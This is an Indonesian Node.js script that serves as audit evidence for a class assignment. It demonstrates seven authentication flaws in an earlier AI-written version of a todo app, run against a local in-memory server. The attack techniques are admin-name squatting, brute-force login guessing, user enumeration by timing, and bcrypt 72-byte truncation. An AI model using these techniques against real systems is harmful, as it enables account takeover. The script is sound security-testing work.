// Skrip serangan terhadap kode VERSI AWAL dari AI (commit b82e641).
// Membuktikan K1–K7 secara langsung, bukan hanya dari membaca kode.
// Pada kode sekarang skrip ini berhenti di langkah K1, karena ensureAdmin
// melempar galat (itulah perbaikannya). Jadi jalankan pada worktree lama:
//
//   git worktree add --detach /tmp/awal b82e641
//   ln -s "$PWD/node_modules" "/tmp/awal/Tugas 5 - Autentikasi dan Peran/node_modules"
//   node bukti/skrip/serangan-versi-awal.mjs "/tmp/awal/Tugas 5 - Autentikasi dan Peran"
//   git worktree remove --force /tmp/awal
//
// Keluarannya tersimpan di bukti/hasil/serangan-versi-awal.txt.
const root = process.argv[2];
const { openDatabase } = await import(root + '/src/db.js');
const { createApp } = await import(root + '/src/app.js');
const { ensureAdmin } = await import(root + '/src/auth.js');
const db = openDatabase(':memory:');
const server = createApp(db).listen(0);
await new Promise(r => server.once('listening', r));
const base = `http://127.0.0.1:${server.address().port}/api`;
async function call(m, p, b, token) {
  const h = {}; if (b !== undefined) h['content-type'] = 'application/json'; if (token) h.authorization = 'Bearer ' + token;
  const t0 = performance.now();
  const res = await fetch(base + p, { method: m, headers: h, body: b === undefined ? undefined : JSON.stringify(b) });
  const txt = await res.text();
  return { s: res.status, b: txt ? JSON.parse(txt) : null, ms: Math.round(performance.now() - t0), h: res.headers };
}
console.log('K1 nama "admin" didaftarkan penyerang sebelum server diberi ADMIN_*');
console.log('register penyerang', (await call('POST', '/auth/register', { username: 'admin', password: 'sandi-penyerang' })).s);
await ensureAdmin(db, 'admin', 'sandi-admin-asli-XYZ');   // restart dengan .env
let r = await call('POST', '/auth/login', { username: 'admin', password: 'sandi-penyerang' });
console.log('login penyerang', r.s, r.b.user?.role, '| admin/users =', (await call('GET', '/admin/users', undefined, r.b.token)).s);
console.log('login sandi asli admin', (await call('POST', '/auth/login', { username: 'admin', password: 'sandi-admin-asli-XYZ' })).s);

console.log('\nK2 ADMIN_PASSWORD diganti (sandi lama bocor)');
const db2 = openDatabase(':memory:');
await ensureAdmin(db2, 'root', 'sandi-lama-bocor');
await ensureAdmin(db2, 'root', 'sandi-baru-rotasi');
const { verifyPassword } = await import(root + '/src/auth.js');
const h = db2.prepare('select password_hash from users').get().password_hash;
console.log('sandi lama masih cocok:', await verifyPassword('sandi-lama-bocor', h), '| sandi baru cocok:', await verifyPassword('sandi-baru-rotasi', h));

console.log('\nK4 /api/todos tanpa token');
r = await call('POST', '/todos', { title: 'dibuat anonim' }); console.log('POST', r.s);
console.log('GET', (await call('GET', '/todos')).s, 'DELETE', (await call('DELETE', '/todos/' + r.b.id)).s);

console.log('\nK5 menebak sandi berulang kali');
await call('POST', '/auth/register', { username: 'budi', password: 'rahasia-budi' });
const codes = [];
for (let i = 0; i < 30; i++) codes.push((await call('POST', '/auth/login', { username: 'budi', password: 'tebakan-' + i })).s);
console.log('30 tebakan:', [...new Set(codes)], 'tebakan ke-31 benar:', (await call('POST', '/auth/login', { username: 'budi', password: 'rahasia-budi' })).s);

console.log('\nK6 /register vs /login untuk nama yang ada');
r = await call('POST', '/auth/register', { username: 'budi', password: 'apa-saja-123' }); console.log('register nama ada:', r.s, r.b.error, r.ms + 'ms');
r = await call('POST', '/auth/register', { username: 'cici', password: 'apa-saja-123' }); console.log('register nama baru:', r.s, r.ms + 'ms');
const t = async (u) => { const a=[]; for (let i=0;i<5;i++) a.push((await call('POST','/auth/login',{username:u,password:'x-salah-123'})).ms); return a.sort((x,y)=>x-y)[2]; };
console.log('login median ms: ada', await t('cici'), '| tidak ada', await t('zzz'));

console.log('\nK7 sandi 72 byte + tambahan saat masuk');
const p72 = 'a'.repeat(72);
await call('POST', '/auth/register', { username: 'dodi', password: p72 });
r = await call('POST', '/auth/login', { username: 'dodi', password: p72 + 'SAMPAH-APA-SAJA' }); console.log('login 72+15 byte:', r.s);

console.log('\nK3 sandi contoh .env.example lolos validasi:', Object.keys((await import(root + '/src/auth.js')).validateCredentials({ username: 'admin', password: 'ganti-dengan-sandi-kuat' }).errors).length === 0);
server.close(); process.exit(0);
r = await call('GET', '/auth/me'); console.log('me tanpa token', r.s, r.h.get('www-authenticate'));
r = await call('GET', '/admin/users', undefined, 'token-palsu'); console.log('admin token palsu', r.s);
server.close();
